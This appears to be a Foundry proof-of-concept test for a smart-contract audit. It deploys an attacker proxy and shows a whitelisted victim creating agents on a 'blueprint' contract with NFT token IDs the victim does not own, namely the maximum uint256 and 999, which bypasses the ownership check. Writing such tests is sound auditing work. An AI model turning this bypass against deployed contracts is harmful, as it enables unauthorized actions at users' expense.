// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract AttackerProxy_9008_L05_r4 {
    function spoof(
        address blueprint,
        bytes32 projectId,
        string memory base64Proposal,
        address worker,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bool ok) {
        (ok,) = blueprint.call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
                projectId,
                base64Proposal,
                worker,
                serverURL,
                tokenId
            )
        );
    }
}

contract Exploit_9008_L05_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xB0B);
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, 1);

        AttackerProxy_9008_L05_r4 proxy = new AttackerProxy_9008_L05_r4();
        _attacker(address(proxy));

        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        // Boundary tokenId: type(uint256).max
        vm.prank(victim);
        bool okMax = proxy.spoof(address(blueprint), keccak256("proj1"), prop, address(0), url, type(uint256).max);
        assertTrue(okMax, "boundary tokenId bypass failed");

        // Dust tokenId not owned by victim
        vm.prank(victim);
        bool okDust = proxy.spoof(address(blueprint), keccak256("proj2"), prop, address(0), url, 999);
        assertTrue(okDust, "dust tokenId bypass failed");
    }
}
